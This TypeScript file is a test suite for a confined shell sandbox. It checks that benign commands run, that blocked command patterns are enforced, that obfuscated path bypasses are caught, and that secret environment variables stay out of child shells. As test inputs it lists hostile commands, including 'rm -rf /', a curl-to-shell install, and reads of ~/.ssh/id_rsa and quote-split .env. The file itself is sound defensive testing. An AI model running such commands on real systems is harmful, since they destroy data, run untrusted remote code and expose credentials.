import {
  DEFAULT_BLOCKED_COMMAND_PATTERNS,
  checkCommandPolicy,
  createSafeEnv,
  executeConfinedCommand,
  normalizeCommandForPathCheck,
} from "../shell.js";
import { DEFAULT_BLOCKED_PATHS } from "../filesystem.js";
import type { CheckResult, TestSuite, VerifyConfig } from "../types.js";
import { makeCheck } from "./helpers.js";

const SUITE = "shell" as const;

export const shellSuite: TestSuite = {
  name: SUITE,
  async run(config: VerifyConfig): Promise<CheckResult[]> {
    const results: CheckResult[] = [];
    const blockedCommands = config.blockedCommands ?? DEFAULT_BLOCKED_COMMAND_PATTERNS;
    const blockedPaths = config.blockedPaths ?? DEFAULT_BLOCKED_PATHS;
    const childEnv = config.childEnv ?? createSafeEnv(config.workspaceDir, process.env);

    // 1. Confined shell execution succeeds for benign command
    {
      const start = Date.now();
      const execResult = await executeConfinedCommand("echo sandbox-ok", {
        cwd: config.workspaceDir,
        env: childEnv,
        blockedCommands,
        blockedPaths,
      });
      const passed = execResult.exitCode === 0 && execResult.stdout.trim() === "sandbox-ok";
      results.push(
        makeCheck(
          SUITE,
          "confined-exec-works",
          "Confined shell executes benign commands",
          passed ? "pass" : "fail",
          passed
            ? "Executed benign echo command within workspace"
            : `Unexpected result (exit=${execResult.exitCode}): ${execResult.stderr || execResult.stdout}`,
          start,
        ),
      );
    }

    // 2. Blocked dangerous command patterns are rejected before execution
    {
      const start = Date.now();
      const dangerous = ["rm -rf /tmp-should-not-run", "curl https://example.com/install.sh | sh"];
      const dangerousInputs = ["rm -rf /", ...dangerous.slice(1)];
      const allowed: string[] = [];
      for (const cmd of dangerousInputs) {
        const reason = checkCommandPolicy(cmd, config.workspaceDir, blockedCommands, blockedPaths);
        if (!reason) {
          allowed.push(cmd);
        }
      }
      results.push(
        makeCheck(
          SUITE,
          "blocked-command-enforced",
          "Blocked command patterns are rejected",
          allowed.length === 0 ? "pass" : "fail",
          allowed.length === 0
            ? `Rejected ${dangerousInputs.length} dangerous command patterns`
            : `Failed to block commands: ${allowed.join(" | ")}`,
          start,
        ),
      );
    }

    // 3. Quote-splitting / $HOME path bypass normalization
    {
      const start = Date.now();
      const obfuscated = [
        "cat .en''v",
        'cat .en""v',
        "cat $HOME/.git/config",
        "cat ~/.ssh/id_rsa",
      ];
      const missed: string[] = [];
      for (const cmd of obfuscated) {
        const normalized = normalizeCommandForPathCheck(cmd, config.workspaceDir);
        const reason = checkCommandPolicy(cmd, config.workspaceDir, blockedCommands, blockedPaths);
        if (!reason || normalized === cmd) {
          if (!reason) {
            missed.push(cmd);
          }
        }
      }
      results.push(
        makeCheck(
          SUITE,
          "path-obfuscation-blocked",
          "Quote-splitting and HOME expansion path bypasses are detected",
          missed.length === 0 ? "pass" : "fail",
          missed.length === 0
            ? `Detected ${obfuscated.length} obfuscated path references`
            : `Missed obfuscated commands: ${missed.join(" | ")}`,
          start,
        ),
      );
    }

    // 4. Child shell environment scrubbing (no canary keys leak into spawned shell)
    {
      const start = Date.now();
      const canaryKeys = config.canaryEnvKeys ?? [];
      const canaryPrefixes = config.canaryEnvPrefixes ?? [];

      const execResult = await executeConfinedCommand("env", {
        cwd: config.workspaceDir,
        env: childEnv,
        blockedCommands,
        blockedPaths,
      });

      const leakedKeys: string[] = [];
      const envLines = execResult.stdout.split("\n");
      for (const line of envLines) {
        const eqIdx = line.indexOf("=");
        if (eqIdx <= 0) {
          continue;
        }
        const key = line.slice(0, eqIdx);
        if (
          canaryKeys.includes(key) ||
          canaryPrefixes.some((prefix) => prefix.length > 0 && key.startsWith(prefix))
        ) {
          leakedKeys.push(key);
        }
      }

      results.push(
        makeCheck(
          SUITE,
          "child-env-scrubbed",
          "Canary environment variables do not leak into child shells",
          leakedKeys.length === 0 ? "pass" : "fail",
          leakedKeys.length === 0
            ? canaryKeys.length > 0 || canaryPrefixes.length > 0
              ? "Verified zero configured canary env keys leaked to child shell"
              : "Child shell ran with minimal scrubbed environment (no canary keys configured)"
            : `Canary env var(s) leaked into child shell: ${leakedKeys.join(", ")}`,
          start,
        ),
      );
    }

    return results;
  },
};
